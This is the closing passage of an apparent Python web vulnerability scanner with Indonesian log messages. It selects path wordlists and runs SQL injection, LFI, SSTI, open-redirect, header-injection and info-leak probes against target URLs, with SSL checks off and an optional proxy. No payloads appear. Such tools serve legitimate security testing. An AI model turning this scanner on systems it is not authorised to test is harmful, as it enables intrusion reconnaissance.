                "common": BUILTIN_PATHS_ADMIN + BUILTIN_PATHS_FILES + BUILTIN_PATHS_API,
                "admin":  BUILTIN_PATHS_ADMIN,
                "files":  BUILTIN_PATHS_FILES,
                "api":    BUILTIN_PATHS_API,
                "vuln":   BUILTIN_PATHS_VULN,
                "full":   BUILTIN_PATHS_ADMIN + BUILTIN_PATHS_FILES + BUILTIN_PATHS_API + BUILTIN_PATHS_VULN,
            }
            wordlist_paths = lists.get(args.wl_type, lists["common"])
            log(f"Wordlist bawaan: {Y}{args.wl_type}{RS} ({C}{len(wordlist_paths)}{RS} path)", "info")

    divider("═", R, 58)
    log(f"Target      : {C}{len(urls)} URL{RS}",          "info")
    log(f"Proxy       : {C}{args.proxy or 'tidak ada'}{RS}","info")
    log(f"Concurrency : {Y}{args.concurrency}{RS}",        "info")
    log(f"Delay       : {Y}{args.delay}s{RS}",             "info")
    log(f"Paths       : {G if do_paths else DM}{do_paths}{RS}","info")
    log(f"SQLi        : {G if do_sqli else DM}{do_sqli}{RS}","info")
    log(f"LFI         : {G if do_lfi else DM}{do_lfi}{RS}", "info")
    log(f"SSTI        : {G if do_ssti else DM}{do_ssti}{RS}","info")
    log(f"Redirect    : {G if do_redirect else DM}{do_redirect}{RS}","info")
    log(f"Headers     : {G if do_headers else DM}{do_headers}{RS}","info")
    log(f"Info Leak   : {G if do_info else DM}{do_info}{RS}","info")
    divider("═", R, 58)

    connector = aiohttp.TCPConnector(limit=args.concurrency, ssl=False)
    async with aiohttp.ClientSession(connector=connector) as session:
        # FIX: scan_urls = target asli saja; crawl cuma info tambahan, TIDAK di-scan ulang
        scan_urls = list(urls)

        if do_crawl:
            for url in list(urls):
                extra = await crawl(session, url, args.proxy)
                if extra:
                    log(f"Crawl temukan {Y}{len(extra)}{RS} link (info saja, tidak di-scan ulang)", "info")

        # Scan HANYA target asli — tidak loop crawl result
        for url in scan_urls:
            log(f"\nScan target: {C}{url}{RS}", "step")
            if do_paths:
                await scan_paths(session, url, args.proxy, wordlist_paths, args.delay, args.show_miss)
            if do_sqli:
                await scan_sqli(session, url, args.proxy, args.delay)
            if do_lfi:
                await scan_lfi(session, url, args.proxy, args.delay)
            if do_redirect:
                await scan_redirect(session, url, args.proxy, args.delay)
            if do_ssti:
                await scan_ssti(session, url, args.proxy, args.delay)
            if do_headers:
                await scan_headers_inject(session, url, args.proxy)
            if do_info:
                await scan_info_leak(session, url, args.proxy)

    print_final_report(args.output)

if __name__ == "__main__":
    print(BANNER)
    args = parse_args()
    asyncio.run(run(args))
